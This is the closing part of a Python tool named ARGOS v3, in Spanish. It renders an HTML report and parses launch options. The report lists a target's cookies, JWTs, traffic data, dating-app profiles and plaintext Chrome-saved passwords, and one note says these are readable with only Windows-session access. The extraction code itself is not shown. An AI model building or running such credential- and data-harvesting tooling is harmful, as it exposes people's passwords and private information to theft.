            f'  <tr><th>App</th><th>Rol</th><th>Nombre</th><th>Edad</th><th>Bio</th><th>Distancia</th></tr>\n'
            f'{"".join(dp_rows)}\n'
            f'</table>'
        )

    pw_section = ""
    if pw:
        pw_rows = []
        for p in pw:
            pwd = p.get('password', '')
            pwd_display = pwd[:30] + ('…' if len(pwd) > 30 else '')
            p_url = p.get("url", "")
            p_url_disp = p_url[:100] + ("…" if len(p_url) > 100 else "")
            pw_rows.append(f'<tr>'
                f'<td style="font-size:11px;color:#666;word-break:break-all" title="{p_url}">{p_url_disp}</td>'
                f'<td>{p.get("username","")}</td>'
                f'<td style="font-family:monospace;color:#ff4444" title="{pwd}">{pwd_display}</td>'
                f'<td>{p.get("times_used",0)}</td>'
                f'</tr>')
        pw_section = (
            f'<h2>6. CONTRASEÑAS GUARDADAS EN CHROME ({len(pw)} entradas)</h2>\n'
            f'<div class="alert">⚠ Accesibles sin admin, solo con acceso a la sesión Windows.</div>\n'
            f'<table>\n'
            f'  <tr><th>URL</th><th>Usuario</th><th>Clave</th><th>Usos</th></tr>\n'
            f'{"".join(pw_rows)}\n'
            f'</table>'
        )

    html = f"""<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<title>ARGOS v3 - {ts}</title>
<style>
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{background:#0d0d0d;color:#d0d0d0;font-family:Consolas,'Courier New',monospace;font-size:13px;padding:20px}}
  h1{{color:#c0392b;font-size:20px;margin-bottom:4px}}
  h2{{color:#888;font-size:13px;border-bottom:1px solid #222;padding-bottom:6px;margin:20px 0 10px}}
  h3{{color:#666;font-size:12px;margin:14px 0 6px}}
  table{{width:100%;border-collapse:collapse}}
  tr{{border-bottom:1px solid #1a1a1a}}
  td,th{{padding:5px 8px;vertical-align:top;text-align:left}}
  th{{color:#555;font-size:11px;border-bottom:1px solid #222}}
  .stat{{display:inline-block;background:#111;border:1px solid #222;padding:10px 20px;margin:6px;border-radius:4px;text-align:center}}
  .stat .n{{font-size:28px;font-weight:bold;display:block}}
  .stat .l{{font-size:11px;color:#666}}
  details summary::-webkit-details-marker{{display:none}}
  pre{{white-space:pre-wrap;word-break:break-all}}
  .alert{{background:#1a0000;border-left:3px solid #ff4444;padding:10px 14px;margin:10px 0;color:#ff8888}}
</style>
</head>
<body>
<h1>ARGOS v3 - Informe de sesión</h1>
<p style="color:#555;font-size:11px">{ts}{target_html}</p>

<div id="argos-controls" style="position:sticky;top:0;z-index:999;background:#111;border-bottom:1px solid #333;padding:8px 12px;margin:-20px -20px 16px -20px">
  <input id="argos-search" type="text" placeholder="Buscar hallazgo..." style="background:#1a1a1a;color:#d0d0d0;border:1px solid #333;padding:6px 12px;width:300px;font-family:monospace;font-size:12px;border-radius:3px">
  <span style="margin-left:12px;color:#555;font-size:11px">Filtrar:</span>
  <button onclick="argos_filter('all')" class="argos-fbtn" style="background:#222;color:#aaa;border:1px solid #333;padding:3px 10px;margin:0 3px;border-radius:3px;cursor:pointer;font-size:11px">Todos</button>
  <button onclick="argos_filter('critico')" class="argos-fbtn" style="background:#4a1111;color:#ff4444;border:1px solid #661111;padding:3px 10px;margin:0 3px;border-radius:3px;cursor:pointer;font-size:11px">CRITICO</button>
  <button onclick="argos_filter('alto')" class="argos-fbtn" style="background:#3a2200;color:#ff8c00;border:1px solid #553300;padding:3px 10px;margin:0 3px;border-radius:3px;cursor:pointer;font-size:11px">ALTO</button>
  <button onclick="argos_filter('medio')" class="argos-fbtn" style="background:#2a2a00;color:#ffd700;border:1px solid #444400;padding:3px 10px;margin:0 3px;border-radius:3px;cursor:pointer;font-size:11px">MEDIO</button>
  <button onclick="argos_filter('bajo')" class="argos-fbtn" style="background:#1a1a1a;color:#757575;border:1px solid #333;padding:3px 10px;margin:0 3px;border-radius:3px;cursor:pointer;font-size:11px">BAJO</button>
  <button onclick="argos_export_json()" style="float:right;background:#1a2a1a;color:#4CAF50;border:1px solid #2a3a2a;padding:3px 10px;margin:0 3px;border-radius:3px;cursor:pointer;font-size:11px">Exportar JSON</button>
</div>

<script>
// ── Búsqueda en tiempo real ──
document.getElementById('argos-search').addEventListener('input', function() {{
  const q = this.value.toLowerCase();
  document.querySelectorAll('table tbody tr, table tr').forEach(function(tr) {{
    if (tr.querySelector('th')) return;
    const text = tr.textContent.toLowerCase();
    tr.style.display = text.includes(q) ? '' : 'none';
  }});
}});

// ── Filtrado por severidad ──
function argos_filter(level) {{
  const sevMap = {{
    'critico': ['CRITICO', 'critical', 'own_session'],
    'alto': ['ALTO', 'high', 'own_session'],
    'medio': ['MEDIO', 'MEDIO-ALTO', 'medium', 'medium-high'],
    'bajo': ['BAJO', 'low', 'info', 'INFO']
  }};
  const targets = sevMap[level] || [];
  document.querySelectorAll('table tbody tr, table tr').forEach(function(tr) {{
    if (tr.querySelector('th')) return;
    const badges = tr.querySelectorAll('span');
    let match = (level === 'all');
    badges.forEach(function(b) {{
      if (targets.some(function(t) {{ return b.textContent.includes(t); }})) match = true;
    }});
    tr.style.display = (level === 'all' || match) ? '' : 'none';
  }});
}}

// ── Secciones colapsables ──
document.querySelectorAll('h2').forEach(function(h2) {{
  h2.style.cursor = 'pointer';
  h2.addEventListener('click', function() {{
    let el = h2.nextElementSibling;
    while (el && el.tagName !== 'H2' && el.tagName !== 'P') {{
      el.style.display = el.style.display === 'none' ? '' : 'none';
      el = el.nextElementSibling;
    }}
  }});
}});

// ── Expandir valores truncados (hover en title) ──
document.querySelectorAll('span[title]').forEach(function(s) {{
  s.style.borderBottom = '1px dotted #555';
}});

// ── Exportar JSON ──
function argos_export_json() {{
  const data = document.getElementById('argos-data');
  if (!data) return;
  const blob = new Blob([data.textContent], {{type: 'application/json'}});
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = 'argos_findings.json';
  a.click();
  URL.revokeObjectURL(url);
}}
</script>

{'<div class="alert">⚠ CREDENCIAL PROPIA CAPTURADA EN TRÁFICO — ' + str(n_crit) + ' contraseña(s) en texto claro. Ver sección Tráfico Propio.</div>' if n_crit else ''}

<div style="margin:16px 0">
  <div class="stat"><span class="n" style="color:#ff4444">{summ['own_creds']}</span><span class="l">datos propios</span></div>
  <div class="stat"><span class="n" style="color:#ff8c00">{summ['exposed']}</span><span class="l">datos objetivo</span></div>
  <div class="stat"><span class="n" style="color:#ffd700">{n_jwt}</span><span class="l">JWTs</span></div>
  <div class="stat"><span class="n" style="color:#7986cb">{summ['headers']}</span><span class="l">fallos cabecera</span></div>
  <div class="stat"><span class="n" style="color:#757575">{summ['cookies']}</span><span class="l">cookies</span></div>
</div>

<h2>1. TRÁFICO — Datos propios (tu sesión)</h2>
<table>
  <tr><th>Score</th><th>Tipo</th><th>Valor</th><th>Severidad</th><th>Fuente</th><th>Juicio</th><th>URL</th><th>Hora</th></tr>
  {''.join(rows_own) if rows_own else '<tr><td colspan="8" style="color:#444">Sin hallazgos propios</td></tr>'}
</table>

<h2>2. TRÁFICO — Datos del objetivo (expuestos)</h2>
<table>
  <tr><th>Score</th><th>Tipo</th><th>Valor</th><th>Severidad</th><th>Fuente</th><th>Juicio</th><th>URL</th><th>Explicación</th><th>Hora</th></tr>
  {''.join(rows_exp) if rows_exp else '<tr><td colspan="9" style="color:#444">Sin hallazgos del objetivo</td></tr>'}
</table>

<h2>3. CABECERAS DE SEGURIDAD</h2>
<h3>Dominio objetivo (fallos relevantes)</h3>
{''.join(target_rows) if target_rows else '<p style="color:#444">Sin fallos en dominio objetivo directo</p>'}
<h3 style="margin-top:14px">CDN / Terceros (ignorar para ataque directo)</h3>
{''.join(cdn_rows)}

<h2>4. COOKIES</h2>
<table>
  <tr><th>Categoría</th><th>Cookie</th><th>Valor</th><th>Dominio</th><th>Flags</th></tr>
  {''.join(cookie_rows) if cookie_rows else '<tr><td colspan="5" style="color:#444">Sin cookies</td></tr>'}
</table>

{dating_section}

{pw_section}

<p style="margin-top:30px;color:#333;font-size:10px">Generado por ARGOS v3 · {ts}</p>

<script id="argos-data" type="application/json">{json.dumps(findings + [dict(type=s.get("label",""), severity=s.get("severity",""), url=s.get("url","")) for s in security_findings] + [dict(type=sf.get("label",""), severity=sf.get("severity",""), value=sf.get("value_preview",""), domain=sf.get("domain","")) for sf in storage_findings], ensure_ascii=False)}</script>

</body>
</html>"""

    for path in [OUTPUT_DIR / "report.html"] + ([session_dir / "report.html"] if session_dir else []):
        with open(path, "w", encoding="utf-8") as f:
            f.write(html)


if __name__ == "__main__":
    if sys.stdout.encoding != 'utf-8':
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
    if sys.stderr.encoding != 'utf-8':
        sys.stderr.reconfigure(encoding='utf-8', errors='replace')

    _argv = sys.argv[1:]

    # ── Flags booleanos ──
    clean       = "--clean"        in _argv
    devtools    = "--devtools"     in _argv
    hook_eval   = "--hook-eval"    in _argv
    deobfuscate = "--deobfuscate"  in _argv

    # ── Flag con valor: --mobile iphone|android|ipad ──
    mobile = None
    if "--mobile" in _argv:
        _mi = _argv.index("--mobile")
        if _mi + 1 < len(_argv) and not _argv[_mi + 1].startswith("--"):
            mobile = _argv[_mi + 1]
        else:
            mobile = "iphone"

    # ── Quitar flags de los argumentos para que no se pasen como URL ──
    _FLAGS = {"--clean", "--devtools", "--hook-eval", "--deobfuscate", "--mobile"}
    args_clean = []
    skip_next = False
    for a in _argv:
        if skip_next:
            skip_next = False
            continue
        if a == "--mobile":
            skip_next = True
            continue
        if a in _FLAGS:
            continue
        args_clean.append(a)

    url = args_clean[0] if args_clean else None

    if clean:
        print(f"  {Y}--clean: Chrome arrancará sin cookies ni caché de sesiones anteriores.{X}")
    if devtools:
        print(f"  {C}--devtools: Extracción completa activada (cookies, DOM, JS globals, fuentes, screenshot...){X}")
    if hook_eval:
        print(f"  {C}--hook-eval: eval() será hooked para capturar código generado dinámicamente{X}")
    if deobfuscate:
        print(f"  {C}--deobfuscate: deofuscación de scripts JS activada{X}")
    if mobile:
        print(f"  {C}--mobile {mobile}: emulación de dispositivo móvil activada{X}")

    run_argos(url, clean_start=clean,
              devtools_mode=devtools, hook_eval=hook_eval,
              mobile=mobile, deobfuscate=deobfuscate)